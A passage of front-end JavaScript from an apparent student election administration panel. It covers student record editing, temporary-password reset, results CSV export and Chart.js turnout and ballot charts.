        fullName: s.name,
        department: s.department || '',
        programId: s.program_id || null,
        schoolYearId: s.school_year_id || null,
        yearLevel: s.year_level || '',
        email: s.email || '',
        status: s.status || 'active',
        accountStatus: s.account_status || 'normal',
        password: '',
    };
    document.getElementById('studentListView').style.display = 'none';
    document.getElementById('studentFormView').style.display = 'block';
    renderStudentForm();
}

function cancelStudentForm(){
    studentDraft = null;
    document.getElementById('studentListView').style.display = 'block';
    document.getElementById('studentFormView').style.display = 'none';
    renderStudentList();
}

function renderStudentForm(){
    const isEdit = !!studentDraft.id;
    const computed = computeYearLevelClient(studentDraft.schoolYearId ? (schoolYearOptions.find(sy => String(sy.id) === String(studentDraft.schoolYearId)) || {}).start_year : null);

    document.getElementById('studentFormView').innerHTML = `
    <div class="wizard-shell student-record-shell">
        <aside class="wizard-stepnav">
            <div class="wizard-stepnav-head"><span>Student record</span><strong>${isEdit ? 'Edit' : 'New'}</strong></div>
            <dl class="record-snapshot">
                <div><dt>Student ID</dt><dd>${escapeHtml(studentDraft.studentId || 'Not assigned')}</dd></div>
                <div><dt>Name</dt><dd>${escapeHtml(studentDraft.fullName || 'Not assigned')}</dd></div>
                <div><dt>Program</dt><dd>${escapeHtml((settingsData.programs || []).find(p => String(p.id) === String(studentDraft.programId))?.name || 'Not assigned')}</dd></div>
                <div><dt>Faculty</dt><dd>${escapeHtml(studentDraft.department || 'Not assigned')}</dd></div>
            </dl>
            <p>Enrollment details determine eligibility. Account access and student status are managed separately.</p>
        </aside>
        <div class="wizard-body">
            <div class="wizard-topbar">
                <button class="back-btn" onclick="cancelStudentForm()">&larr; Voter roll</button>
                <div class="wizard-title"><span class="eyebrow">${isEdit ? 'Maintain enrollment' : 'New enrollment'}</span><h2>${isEdit ? 'Edit student record' : 'Register a student'}</h2></div>
                <button class="btn btn-secondary btn-sm" onclick="cancelStudentForm()">Cancel</button>
            </div>
            <div id="studentFormError"></div>
            <div class="wizard-section">
                <div class="wizard-section-heading"><div><h3>Enrollment details</h3><p>Identity, program, faculty, and year level used to determine election eligibility.</p></div></div>
                <div class="two-col">
            <div class="form-row"><label>Student ID</label><input type="text" id="s_studentId" maxlength="20" value="${escapeHtml(studentDraft.studentId)}" oninput="studentDraft.studentId=this.value"></div>
            <div class="form-row"><label>Full Name</label><input type="text" id="s_fullName" maxlength="100" value="${escapeHtml(studentDraft.fullName)}" oninput="studentDraft.fullName=this.value"></div>
            <div class="form-row"><label>Faculty</label>
                <select id="s_department" onchange="onStudentFacultyChange(this.value)">
                    <option value="">Select</option>
                    ${departmentOptions.map(d => { const v = escapeHtml(d); return `<option value="${v}" ${studentDraft.department===d?'selected':''}>${v}</option>`; }).join('')}
                </select>
            </div>
            <div class="form-row"><label>Program</label>
                <select id="s_program" onchange="studentDraft.programId=parseInt(this.value,10)||null">
                    <option value="">Select</option>
                    ${(settingsData.programs || []).filter(p => p.department_id === (settingsData.departments || []).find(d => d.code === studentDraft.department)?.id).map(p => `<option value="${p.id}" ${String(studentDraft.programId)===String(p.id)?'selected':''}>${escapeHtml(p.name)}</option>`).join('')}
                </select>
                <p class="pw-hint">Choose the student's major within the selected faculty.</p>
            </div>
            <div class="form-row"><label>School Year Started</label>
                <select id="s_schoolYear" onchange="onStudentSchoolYearChange(this.value)">
                    <option value="">Select</option>
                    ${schoolYearOptions.map(sy => `<option value="${sy.id}" ${String(sy.id) === String(studentDraft.schoolYearId)?'selected':''}>${escapeHtml(sy.label)}${sy.is_active?' (current)':''}</option>`).join('')}
                </select>
                ${!schoolYearOptions.length ? '<p class="pw-hint">No school years set up yet — add one in Settings first.</p>' : ''}
            </div>
            <div class="form-row"><label>Year Level</label>
                ${(() => {
                    const locked = studentDraft.accountStatus === 'normal' && !!computed.label;
                    const opts = yearOptions.slice();
                    if (studentDraft.yearLevel && !opts.includes(studentDraft.yearLevel)) opts.push(studentDraft.yearLevel);
                    return `<select id="s_yearLevel" ${locked ? 'disabled' : ''} onchange="onStudentYearLevelChange(this.value)">
                        <option value="">${computed.blocked ? 'Select current year level' : 'Select'}</option>
                        ${opts.map(y => `<option value="${escapeHtml(y)}" ${studentDraft.yearLevel===y?'selected':''}>${escapeHtml(y)}</option>`).join('')}
                    </select>`;
                })()}
                <p class="pw-hint">${studentDraft.accountStatus === 'normal' && computed.label
                    ? 'Locked — computed from School Year. Set a repeater Student Status (or pick a different level) to edit it.'
                    : (computed.blocked
                        ? 'Past 4 years — pick their actual current level and a Student Status.'
                        : 'Editable for repeaters and undergrads. Picking a level that differs from the computed one switches Student Status to Repeating.')}</p>
            </div>
            <div class="form-row"><label>Email</label><input type="text" id="s_email" maxlength="100" value="${escapeHtml(studentDraft.email)}" oninput="studentDraft.email=this.value"></div>
            <div class="form-row"><label>Access Status</label>
                <select id="s_status" onchange="studentDraft.status=this.value">
                    <option value="active" ${studentDraft.status==='active'?'selected':''}>Active</option>
                    <option value="unregistered" ${studentDraft.status==='unregistered'?'selected':''}>Unregistered</option>
                    <option value="suspended" ${studentDraft.status==='suspended'?'selected':''}>Suspended</option>
                </select>
                <p class="pw-hint">Whether this account can log in at all.</p>
            </div>
            <div class="form-row"><label>Student Status</label>
                <select id="s_accountStatus" onchange="onStudentLifecycleChange(this.value)">
                    ${Object.keys(ACCOUNT_STATUS_LABEL).map(k => `<option value="${k}" ${studentDraft.accountStatus===k?'selected':''}>${ACCOUNT_STATUS_LABEL[k]}</option>`).join('')}
                </select>
                <p class="pw-hint">Set this when a student repeats a year, drops, is suspended-but-still-enrolled, or graduates — it controls how their year level is handled at the next login.</p>
                ${studentDraft.accountStatus === 'graduated' ? `<p class="pw-hint" style="color:#b45309;">Auto-graduated accounts are also Suspended and cannot log in. Restoring a student who is actually still enrolled: pick a "still completing requirements" Student Status <em>and</em> set Access Status to Active.</p>` : ''}
            </div>
        </div>
    </div>
    <div class="wizard-section">
        <div class="wizard-section-heading"><div><h3>Access &amp; recovery</h3><p>Set a password or issue a one-time recovery credential.</p></div></div>
        <div class="form-row password-field">
            <label>${isEdit ? 'Set New Password (leave blank to keep current)' : 'Set Password (optional)'}</label>
            <div class="pw-field">
                <input type="password" id="s_password" value="${escapeHtml(studentDraft.password)}" oninput="studentDraft.password=this.value">
                <button type="button" class="pw-toggle-btn" onclick="toggleStudentPassword(this)">
                    <svg class="pw-icon-on" viewBox="0 0 24 24" fill="none" stroke-width="2"><path d="M1 12s4-7 11-7 11 7 11 7-4 7-11 7-11-7-11-7Z"/><circle cx="12" cy="12" r="3"/></svg>
                    <svg class="pw-icon-off" viewBox="0 0 24 24" fill="none" stroke-width="2"><path d="M17.94 17.94A10.94 10.94 0 0 1 12 19c-7 0-11-7-11-7a20.3 20.3 0 0 1 5.06-5.94M9.9 4.24A10.4 10.4 0 0 1 12 4c7 0 11 7 11 7a20.3 20.3 0 0 1-2.16 3.19M14.12 14.12a3 3 0 1 1-4.24-4.24"/><line x1="1" y1="1" x2="23" y2="23"/></svg>
                </button>
            </div>
            <p class="pw-hint">Passwords are hashed. Setting a new one marks account Active.</p>
        </div>
        ${isEdit ? `<div class="form-row" style="max-width:460px;">
            <label>Account Recovery</label>
            <button type="button" class="btn btn-danger btn-sm" onclick="resetStudentPassword()" title="Issue a one-time temporary password">Reset Password</button>
            <p class="pw-hint">Issues a one-time temporary password (shown once). The student must set a real password at their next login - voting stays locked until they do.</p>
        </div>` : ''}
    </div>
            <div class="wizard-footer">
                <span>${isEdit ? 'Changes update this student record only.' : 'The student can sign in after registration is saved.'}</span>
                <button class="btn btn-primary" onclick="saveStudent()">${isEdit ? 'Save student changes' : 'Register student'}</button>
            </div>
        </div>
    </div>
    `;
}

function studentComputed(){
    const sy = schoolYearOptions.find(sy => String(sy.id) === String(studentDraft.schoolYearId));
    return computeYearLevelClient(sy ? sy.start_year : null);
}
function onStudentFacultyChange(v){
    studentDraft.department = v;
    studentDraft.programId = null;
    renderStudentForm();
}
function onStudentSchoolYearChange(v){
    studentDraft.schoolYearId = v ? parseInt(v, 10) : null;
    const c = studentComputed();
    // Normal students always follow the computed level; for repeaters only fill
    // it in when empty, so a deliberate lower level is never overwritten.
    if (c.label && (studentDraft.accountStatus === 'normal' || !studentDraft.yearLevel)) studentDraft.yearLevel = c.label;
    renderStudentForm();
}
function onStudentYearLevelChange(v){
    studentDraft.yearLevel = v;
    const c = studentComputed();
    if (studentDraft.accountStatus === 'normal' && v && v !== c.label) {
        studentDraft.accountStatus = 'repeating'; // a suggestion — the admin can change it
        showToast('Level differs from the computed one, so Student Status was set to Repeating. Change it if needed.', 'info');
    }
    renderStudentForm();
}
function onStudentLifecycleChange(v){
    studentDraft.accountStatus = v;
    if (v === 'normal') {
        const c = studentComputed();
        if (c.label) studentDraft.yearLevel = c.label; // back to automatic: recompute + lock
    }
    renderStudentForm();
}

function toggleStudentPassword(btn){
    const input = document.getElementById('s_password');
    const isHidden = input.type === 'password';
    input.type = isHidden ? 'text' : 'password';
    btn.classList.toggle('is-visible', isHidden);
}

// Issues a one-time temporary password (Batch B2 - password recovery
// without an email service). The clear value is shown ONCE via toast;
// only the hash is stored, and users.password_reset_pending forces the
// student through the change-password gate at their next login.
async function resetStudentPassword(){
    const confirmed = await showConfirmModal({
        title: "Reset this student's password?",
        message: `A one-time temporary password will be generated for ${studentDraft.fullName || 'this student'}. It is shown only once - write it down now. They must choose a new password at their next login.`,
        confirmLabel: 'Generate Temporary Password',
    });
    if (!confirmed) return;
    try {
        const res = await fetch(STUDENTS_API, {
            method: 'PUT',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, id: studentDraft.id, resetPassword: true})
        });
        const data = await res.json();
        if (res.ok && data.success) {
            allStudentsCache = null;
            addLog(`Reset password for ${studentDraft.fullName} (${studentDraft.studentId})`);
            showToast(`Temporary password for ${studentDraft.studentId}: ${data.temp_password} - shown once.`, 'info', { duration: 30000 });
        } else {
            showToast(data.error || 'Failed to reset password.', 'error');
        }
    } catch (e) { showToast('Network error. Please try again.', 'error'); }
}
async function saveStudent(){
    // Clear any previous inline error states before re-validating.
    ['s_studentId','s_fullName','s_department','s_program','s_schoolYear','s_password','s_yearLevel','s_accountStatus'].forEach(id => {
        document.getElementById(id)?.classList.remove('field-invalid');
    });
    document.querySelectorAll('#studentFormView .field-error-msg').forEach(el => el.remove());

    const studentId = document.getElementById('s_studentId').value.trim();
    const fullName = document.getElementById('s_fullName').value.trim();
    const department = document.getElementById('s_department').value;
    const programId = document.getElementById('s_program').value;
    const schoolYearId = document.getElementById('s_schoolYear').value;
    const email = document.getElementById('s_email').value.trim();
    const status = document.getElementById('s_status').value;
    const accountStatus = document.getElementById('s_accountStatus').value;
    const password = document.getElementById('s_password').value;

    // Inline, field-level validation: mark exactly which fields are the
    // problem instead of one generic banner the admin has to cross-reference.
    const invalidFields = [];
    if (!studentId) invalidFields.push(['s_studentId', 'Student ID is required.']);
    if (!fullName) invalidFields.push(['s_fullName', 'Full name is required.']);
    if (!department) invalidFields.push(['s_department', 'Select a faculty.']);
    if (!programId) invalidFields.push(['s_program', 'Select a program.']);
    if (!schoolYearId) invalidFields.push(['s_schoolYear', 'Select a school year.']);
    if (password && (password.length < 8 || !/[A-Za-z]/.test(password) || !/\d/.test(password))) invalidFields.push(['s_password', 'Use at least 8 characters with letters and numbers.']);
    if (accountStatus !== 'normal' && !studentDraft.yearLevel) invalidFields.push(['s_yearLevel', 'Select a year level.']);
    if (accountStatus === 'normal' && schoolYearId && studentComputed().blocked) invalidFields.push(['s_accountStatus', 'Past 4 years — choose a Student Status.']);

    if (invalidFields.length) {
        invalidFields.forEach(([id, msg], i) => {
            const el = document.getElementById(id);
            if (!el) return;
            el.classList.add('field-invalid');
            const errEl = document.createElement('div');
            errEl.className = 'field-error-msg';
            errEl.textContent = msg;
            el.closest('.form-row')?.appendChild(errEl);
            if (i === 0) el.focus();
        });
        document.getElementById('studentFormError').innerHTML = `<div class="alert alert-error">Please fix the ${invalidFields.length} highlighted field${invalidFields.length===1?'':'s'} below.</div>`;
        return;
    }

    const payload = {
        csrf_token: CSRF_TOKEN,
        student_id: studentId,
        fullName, department, programId: parseInt(programId, 10), schoolYearId: parseInt(schoolYearId, 10), email, status, accountStatus, yearLevel: studentDraft.yearLevel
    };
    if (password) payload.password = password;
    if (studentDraft.id) payload.id = studentDraft.id;

    try {
        const method = studentDraft.id ? 'PUT' : 'POST';
        const res = await fetch(STUDENTS_API, {
            method: method,
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify(payload)
        });
        const data = await res.json();
        if (res.ok) {
            addLog(`${studentDraft.id ? 'Updated' : 'Registered'} student: ${fullName}`);
            showToast(`${studentDraft.id ? 'Student updated' : 'Student registered'}.`, 'success');
            allStudentsCache = null; // invalidate cache so the next render pulls fresh data
            cancelStudentForm();
        } else {
            document.getElementById('studentFormError').innerHTML = `<div class="alert alert-error">${escapeHtml(data.error || 'Save failed.')}</div>`;
        }
    } catch (e) {
        document.getElementById('studentFormError').innerHTML = '<div class="alert alert-error">Network error.</div>';
    }
}

// ------------------------------------------------------------------
// RESULTS PANEL (show all elections results)
// ------------------------------------------------------------------
function visibilityButtons(electionId, current){
    const opts = [
        {key:'always', label:'Always public'},
        {key:'after', label:'After close'},
        {key:'never', label:'Admin only'},
    ];
    return `<div class="pill-toggle" role="group" aria-label="Student results visibility">` + opts.map(o =>
        `<button type="button" class="${o.key===current?'selected':''}" aria-pressed="${o.key===current}" onclick="setElectionVisibility(${electionId}, '${o.key}')">${o.label}</button>`
    ).join('') + `</div>`;
}

// Builds a CSV of every position/candidate/vote-count for one election
// (as returned by GET elections.php?id=...) and triggers a download.
function exportResultsCSV(detail){
    const positions = detail.positions || [];
    if (!positions.length) { showToast('No positions to export for this election yet.', 'warning'); return; }
    const headers = ['Position','Candidate','Department','Year Level','Party','Votes','Share of Position Votes (%)'];
    const rows = [];
    positions.forEach(pos => {
        const cands = pos.candidates || [];
        const total = cands.reduce((a,c) => a + (c.vote_count || 0), 0);
        cands.forEach(c => {
            const votes = c.vote_count || 0;
            const pct = total > 0 ? Math.round((votes/total)*100) : 0;
            rows.push([pos.title, c.name, c.department || '', c.candidate_year || '', c.party || '', votes, pct]);
        });
    });
    if (!rows.length) { showToast('No candidates to export for this election yet.', 'warning'); return; }
    downloadCSV(`${detail.name.replace(/[^a-z0-9]+/gi, '_')}_results.csv`, headers, rows);
    showToast('Results exported to CSV.', 'success');
}

// Three distinct modes, so the read-only view and the controls that change
// data are never tangled together:
//
//   'overview' charts across the selected school year. Purely read-only — no
//              visibility pills, no edit affordances. This is the default.
//   'detail'   the tallies for one election, plus the student-visibility
//              control and the CSV export. This is where you act.
//   'reports'  print-only official documents for the selected school year.
let resultsView = 'overview'; // 'overview' | 'detail' | 'reports'
let resultsSchoolYearId = null;
let resultsElectionId = null;
let resultsRenderToken = 0;
let reportGenerateToken = 0;

function resultsSchoolYearList(){
    return schoolYearOptions.length ? schoolYearOptions : (activeSchoolYear ? [activeSchoolYear] : []);
}

function ensureResultsSchoolYearId(){
    const years = resultsSchoolYearList();
    if (resultsSchoolYearId !== null && years.some(sy => String(sy.id) === String(resultsSchoolYearId))) {
        return resultsSchoolYearId;
    }
    const current = years.find(sy => String(sy.start_year) === String(currentSchoolYearStartYearClient()))
        || years.find(sy => sy.is_active)
        || years[0];
    resultsSchoolYearId = current ? String(current.id) : null;
    return resultsSchoolYearId;
}

function filterResultsElections(elections, schoolYearId){
    if (schoolYearId === null || schoolYearId === undefined || schoolYearId === '') return [];
    return elections.filter(e => String(e.target_school_year_id) === String(schoolYearId));
}

function resultsSchoolYearOptions(elections, selectedId = resultsSchoolYearId){
    const counts = {};
    elections.forEach(e => {
        const key = e.target_school_year_id == null ? 'none' : String(e.target_school_year_id);
        counts[key] = (counts[key] || 0) + 1;
    });
    const years = schoolYearOptions.length ? schoolYearOptions : (activeSchoolYear ? [activeSchoolYear] : []);
    return years.map(sy =>
        `<option value="${escapeHtml(sy.id)}"${String(selectedId) === String(sy.id) ? ' selected' : ''}>${escapeHtml(sy.label)} · ${counts[String(sy.id)] || 0}</option>`
    ).join('');
}

function resultsSchoolYearPicker(elections){
    const years = resultsSchoolYearList();
    if (!years.length) return '';
    const selectedId = ensureResultsSchoolYearId();
    const scoped = filterResultsElections(elections, selectedId);
    return `
        <div class="register-tools results-year-tools">
            <div class="register-tools-summary"><span class="eyebrow">Filter the results</span><span>${scoped.length} of ${elections.length} records in view</span></div>
            <label class="field-inline" for="resultsSchoolYearFilter"><span>School year</span><select id="resultsSchoolYearFilter" onchange="changeResultsSchoolYear(this.value)">${resultsSchoolYearOptions(elections, selectedId)}</select></label>
        </div>`;
}

function changeResultsSchoolYear(value){
    if (!value || value === 'all') return;
    resultsSchoolYearId = String(value);
    resultsElectionId = null;
    lastReportData = null;
    reportGenerateToken++;
    renderResults();
}

function changeResultsElection(value){
    resultsElectionId = value ? String(value) : null;
    lastReportData = null;
    reportGenerateToken++;
    resultsView = 'detail';
    renderResults();
}

// Chart.js instances are tracked by canvas id so a re-render can destroy
// the previous ones. Without this, every tab switch leaks a live Chart
// instance that keeps its resize listener and animation loop alive, and
// the canvas it was bound to goes stale.
const resultsCharts = {};

// Details backing the overview charts, kept so a light/dark switch can
// re-render them without re-fetching the elections API.
let overviewDetailsCache = [];

function destroyResultsCharts(){
    Object.keys(resultsCharts).forEach(id => {
        const c = resultsCharts[id];
        if (c) { try { c.destroy(); } catch (e) { /* already gone */ } }
        delete resultsCharts[id];
    });
}

// Re-renders the live Results charts after a light/dark switch so grid,
// text, and slice-separation colors follow the active theme.
function updateResultsChartsTheme(){
    const hasLiveCharts = Object.values(resultsCharts).some(Boolean);
    if (!hasLiveCharts) return;
    destroyResultsCharts();
    if (resultsView === 'overview') renderResultsCharts(overviewDetailsCache);
}

function chartLibReady(){ return typeof Chart !== 'undefined'; }

function resultsTabBar(){
    // Each mode gets its own literal `resultsView='…'` call site rather
    // than a shared loop, so the three entry points stay greppable.
    // The "Reports & Export" entry is deliberately NOT a third pill: it is
    // the panel's export surface, so it sits alone on the right end of the
    // header row styled like every other primary action (e.g. "+ Register
    // Student"), while Overview / Election Detail are a segmented VIEW
    // switch - they change what the panel shows, so they get one joined
    // track with a filled active segment, not loose sort-style pills.
    return `
    <div class="results-mode-bar">
        <div class="view-switch" role="group" aria-label="Results view">
            <button type="button" class="${resultsView==='overview'?'selected':''}" aria-pressed="${resultsView==='overview'}" onclick="resultsView='overview'; renderResults();">Results overview</button>
            <button type="button" class="${resultsView==='detail'?'selected':''}" aria-pressed="${resultsView==='detail'}" onclick="resultsView='detail'; renderResults();">Election detail</button>
        </div>
        <button type="button" class="btn btn-primary${resultsView==='reports'?' reports-btn-active':''}" onclick="resultsView='reports'; renderResults();">Official reports</button>
    </div>`;
}

// focusId deep-links one record from the election register or results table.
async function renderResults(focusId){
    const renderToken = ++resultsRenderToken;
    reportGenerateToken++;
    destroyResultsCharts();
    if (focusId) {
        resultsView = 'detail';
        return renderDetailView(focusId, renderToken);
    }
    if (resultsView === 'reports') return renderReportsView(renderToken);
    if (resultsView === 'detail')  return renderDetailView(null, renderToken);
    return renderOverviewView(renderToken);
}

// ------------------------------------------------------------------
// OVERVIEW — charts only, no controls
// ------------------------------------------------------------------
// Reads the theme's text/border colors so axis labels and gridlines stay
// legible in dark mode instead of being hardcoded to dark grey.
function chartTheme(){
    const dark = document.documentElement.getAttribute('data-theme') === 'dark';
    const styles = getComputedStyle(document.documentElement);
    const accent = styles.getPropertyValue('--brand-green-accent').trim();
    const primary = styles.getPropertyValue('--brand-green-primary').trim();
    return {
        text: dark ? '#9ca3af' : '#475569',
        grid: dark ? 'rgba(156,163,175,.16)' : 'rgba(100,116,139,.14)',
        // Softer vertical gridline tint for the turnout chart, plus strong
        // ink for value labels drawn onto the canvas.
        gridSoft: dark ? 'rgba(148,163,184,.12)' : 'rgba(100,116,139,.10)',
        ink: dark ? '#e7ecf5' : '#0f172a',
        value: dark ? '#cbd5e1' : '#334155',
        surface: styles.getPropertyValue('--surface').trim() || (dark ? '#111a2c' : '#ffffff'),
        tooltipBg: dark ? '#181b1e' : '#0f172a',
        accent: accent || (dark ? '#2ea062' : '#16a34a'),
        primary: primary || (dark ? '#1f7a4c' : '#15803d'),
    };
}

// Draws the exact percentage just past each turnout bar's rounded right
// end, so the figures are readable without hovering.
const turnoutValueLabelsPlugin = {
    id: 'turnoutValueLabels',
    afterDatasetsDraw(chart){
        const meta = chart.getDatasetMeta(0);
        if (!meta || !meta.data || !meta.data.length) return;
        const theme = chartTheme();
        const ctx = chart.ctx;
        ctx.save();
        ctx.fillStyle = theme.value;
        ctx.font = '600 11px Inter, system-ui, sans-serif';
        ctx.textAlign = 'left';
        ctx.textBaseline = 'middle';
        meta.data.forEach((bar, index) => {
            ctx.fillText(`${chart.data.datasets[0].data[index]}%`, bar.x + 6, bar.y);
        });
        ctx.restore();
    },
};

// Fills the doughnut hole with the shared total, so the headline figure
// sits exactly in the hollow center the slices ring around.
const donutCenterLabelPlugin = {
    id: 'donutCenterLabel',
    afterDraw(chart){
        const meta = chart.getDatasetMeta(0);
        if (!meta || !meta.data || !meta.data.length) return;
        const { x, y } = meta.data[0].getProps(['x', 'y'], true);
        const total = chart.data.datasets[0].data.reduce((sum, value) => sum + value, 0);
        const theme = chartTheme();
        const ctx = chart.ctx;
        ctx.save();
        ctx.textAlign = 'center';
        ctx.textBaseline = 'middle';
        ctx.fillStyle = theme.ink;
        ctx.font = '700 24px Sora, system-ui, sans-serif';
        ctx.fillText(total.toLocaleString(), x, y - 9);
        ctx.fillStyle = theme.text;
        ctx.font = '500 11px Inter, system-ui, sans-serif';
        ctx.fillText('Total ballots', x, y + 12);
        ctx.restore();
    },
};

function chartPalette(){
    const theme = chartTheme();
    // Brand greens lead (the largest slice is always in the accent), then a
    // muted supporting set sharing one saturation weight so the slices read
    // as one family instead of clashing defaults.
    return [theme.accent, theme.primary, '#0d9488', '#0284c7', '#d97706', '#64748b', '#7c3aed', '#be123c'];
}

function chartBaseOptions(extra){
    const t = chartTheme();
    const base = {
        responsive: true,
        maintainAspectRatio: false,
        animation: { duration: 400 },
        plugins: {
            legend: { labels: { color: t.text, boxWidth: 12, font: { size: 11 } } },
            tooltip: {
                backgroundColor: t.tooltipBg,
                titleFont: { size: 12 },
                bodyFont: { size: 12 },
                padding: 10,
                cornerRadius: 6,
            },
        },
        scales: {
            x: { ticks: { color: t.text, font: { size: 11 } }, grid: { color: t.grid } },
            y: { ticks: { color: t.text, font: { size: 11 } }, grid: { color: t.grid } },
        },
    };
    const supplied = extra || {};
    return Object.assign(base, supplied, {
        plugins: Object.assign({}, base.plugins, supplied.plugins || {}, {
            legend: Object.assign({}, base.plugins.legend, (supplied.plugins || {}).legend || {}),
            tooltip: Object.assign({}, base.plugins.tooltip, (supplied.plugins || {}).tooltip || {}),
        }),
    });
}

function chartEmpty(msg){
    return `<div class="chart-empty">${escapeHtml(msg)}</div>`;
}

function chartShowEmpty(canvas, msg){
    const box = canvas.closest('.chart-box');
    if (!box) return;
    box.style.height = '';
    box.classList.add('is-empty');
    box.innerHTML = chartEmpty(msg);
}

function resultChartOrganization(detail){
    if (detail.type !== 'DSG') return 'SSG';
    const faculty = String(detail.department || 'Faculty not assigned');
    const compactNames = {
        'Faculty of Business and Management Education': 'Business & Mgmt.',
        'Faculty of Criminology': 'Criminology',
        'Faculty of Information and Communication Technology': 'ICT',
        'Faculty of Nursing': 'Nursing',
        'Faculty of Teacher Education': 'Teacher Education',
        'Faculty of Liberal Arts': 'Liberal Arts',
    };
    return compactNames[faculty] || shortName(faculty.replace(/^Faculty of /, ''), 24);
}

function resultChartLabel(detail){
    const organization = resultChartOrganization(detail);
    return `${detail.target_school_year_label ? detail.target_school_year_label + ' · ' : ''}${organization}`;
}

function resultTurnoutPercent(detail){
    const suppliedPct = Number(detail?.turnout_pct);
    const eligible = Math.max(0, Number(detail?.eligible_voters) || 0);
    const ballots = Math.max(0, Number(detail?.ballots_cast) || 0);
    const pct = Number.isFinite(suppliedPct) ? suppliedPct : (eligible > 0 ? ballots / eligible * 100 : 0);
    return Math.round(Math.max(0, Math.min(100, pct)) * 10) / 10;
}

function resultsTurnoutSeries(details){
    return details
        .filter(detail => !['draft', 'scheduled', 'upcoming'].includes(String(detail.status || '').toLowerCase()))
        .slice()
        .sort((a, b) => String(b.start_date || '').localeCompare(String(a.start_date || '')) || (Number(b.id) || 0) - (Number(a.id) || 0))
        .slice(0, 8)
        .map(detail => {
            const eligible = Math.max(0, Number(detail.eligible_voters) || 0);
            const ballots = Math.max(0, Number(detail.ballots_cast) || 0);
            return {
                label: resultChartLabel(detail),
                fullName: String(detail.name || 'Election'),
                turnout: resultTurnoutPercent(detail),
                ballots,
                eligible,
            };
        });
}

function resultsBallotSeries(details){
    const totals = new Map();
    details.forEach(detail => {
        if (['draft', 'scheduled', 'upcoming'].includes(String(detail.status || '').toLowerCase())) return;
        const organization = detail.type === 'DSG'
            ? String(detail.department || 'Faculty not assigned')
            : 'School-wide SSG';
        totals.set(organization, (totals.get(organization) || 0) + Math.max(0, Number(detail.ballots_cast) || 0));
    });
    return Array.from(totals, ([fullName, ballots]) => ({
        label: fullName === 'School-wide SSG' ? fullName : resultChartOrganization({ type: 'DSG', department: fullName }),
        fullName,
        ballots,
    }))
        .filter(item => item.ballots > 0)
        .sort((a, b) => b.ballots - a.ballots || a.fullName.localeCompare(b.fullName));
}

function renderResultsCharts(details){
    const turnoutCanvas = document.getElementById('resultsTurnoutChart');
    const ballotsCanvas = document.getElementById('resultsBallotsChart');
    if (!turnoutCanvas || !ballotsCanvas) return;

    if (!chartLibReady()) {
        chartShowEmpty(turnoutCanvas, 'Charts are unavailable. The full participation register is still shown below.');
        chartShowEmpty(ballotsCanvas, 'Charts are unavailable. Open any election to review its candidate tallies.');
        return;
    }

    const turnout = resultsTurnoutSeries(details);
    if (!turnout.length) {
        chartShowEmpty(turnoutCanvas, 'Turnout appears after an election opens.');
    } else {
        const theme = chartTheme();
        // The chart is already scoped to one school year, so bar labels carry
        // the organization only; the year is named once in the card subtitle.
        const labels = turnout.map(item => item.label.split(' · ').pop());
        const options = chartBaseOptions({
            indexAxis: 'y',
            layout: { padding: { right: 48 } },
            plugins: { legend: { display: false } },
        });
        options.scales.x.beginAtZero = true;
        options.scales.x.max = 100;
        options.scales.x.ticks.callback = value => `${value}%`;
        options.scales.x.grid.color = theme.gridSoft;
        options.scales.x.border = { display: false };
        options.scales.y.ticks.autoSkip = false;
        options.scales.y.grid.display = false;
        options.plugins.tooltip.callbacks = {
            title: items => turnout[items[0].dataIndex].fullName,
            label: item => {
                const row = turnout[item.dataIndex];
                return `${row.turnout}% turnout · ${row.ballots.toLocaleString()} of ${row.eligible.toLocaleString()} eligible`;
            },
        };
        resultsCharts.turnout = new Chart(turnoutCanvas, {
            type: 'bar',
            data: {
                labels,
                datasets: [{
                    label: 'Turnout',
                    data: turnout.map(item => item.turnout),
                    backgroundColor: theme.accent,
                    borderColor: theme.accent,
                    // Only the right end rounds: 'start' keeps the axis edge
                    // square so the bar reads as growing out of the y-axis.
                    borderRadius: 4,
                    borderSkipped: 'start',
                    maxBarThickness: 24,
                }],
            },
            options,
            plugins: [turnoutValueLabelsPlugin],
        });
    }

    const ballots = resultsBallotSeries(details);
    if (!ballots.length) {
        chartShowEmpty(ballotsCanvas, 'Ballot totals appear after voting begins.');
    } else {
        const options = chartBaseOptions({
            cutout: '68%',
            plugins: {
                legend: {
                    display: true,
                    position: 'right',
                    labels: { boxWidth: 10, boxHeight: 10, padding: 12 },
                },
            },
        });
        // A doughnut is angular, not cartesian: dropping the scale config
        // keeps stray axes, tick numbers and gridlines off the canvas.
        delete options.scales;
        options.plugins.tooltip.callbacks = {
            title: items => ballots[items[0].dataIndex].fullName,
            label: item => {
                const total = ballots.reduce((sum, row) => sum + row.ballots, 0);
                const share = total ? Math.round(ballots[item.dataIndex].ballots / total * 1000) / 10 : 0;
                return `${ballots[item.dataIndex].ballots.toLocaleString()} ballots · ${share}% of total`;
            },
        };
        const palette = chartPalette();
        resultsCharts.ballots = new Chart(ballotsCanvas, {
            type: 'doughnut',
            data: {
                // Counts live in the legend so the chart body stays clean.
                labels: ballots.map(item => `${shortName(item.label, 24)} (${item.ballots.toLocaleString()})`),
                datasets: [{
                    label: 'Ballots recorded',
                    data: ballots.map(item => item.ballots),
                    backgroundColor: ballots.map((_, index) => palette[index % palette.length]),
                    borderColor: chartTheme().surface,
                    borderWidth: 2,
                    hoverOffset: 6,
                }],
            },
            options,
            plugins: [donutCenterLabelPlugin],
        });
    }
}

async function renderOverviewView(renderToken = resultsRenderToken){
    const el = document.getElementById('panel-results');
    el.innerHTML = resultsTabBar() + '<div class="skeleton skel-card" style="height:260px;"></div>';

    let allElections = [];
    try {
        const res = await fetch(ELECTIONS_API);
        allElections = await res.json();
    } catch (e) {
        if (renderToken === resultsRenderToken) el.innerHTML = resultsTabBar() + '<div class="alert alert-error">Could not load elections.</div>';
        return;
    }
    if (renderToken !== resultsRenderToken) return;

    ensureResultsSchoolYearId();
    const scopedElections = filterResultsElections(allElections, resultsSchoolYearId);
    const yearTools = resultsSchoolYearPicker(allElections);
    const live = scopedElections.filter(e => e.status !== 'draft');
    if (!live.length) {
        el.innerHTML = resultsTabBar() + `
            <div class="register-heading compact">
                <div><h2>Results overview</h2><p>Participation and contest status for the selected school year.</p></div>
            </div>
            ${yearTools}
            <div class="empty-state"><span class="empty-code">00</span><h3>No elections in this school year</h3><p>Choose another school year or add an election targeted at this one.</p></div>`;
        return;
    }

    let details = [];
    try {
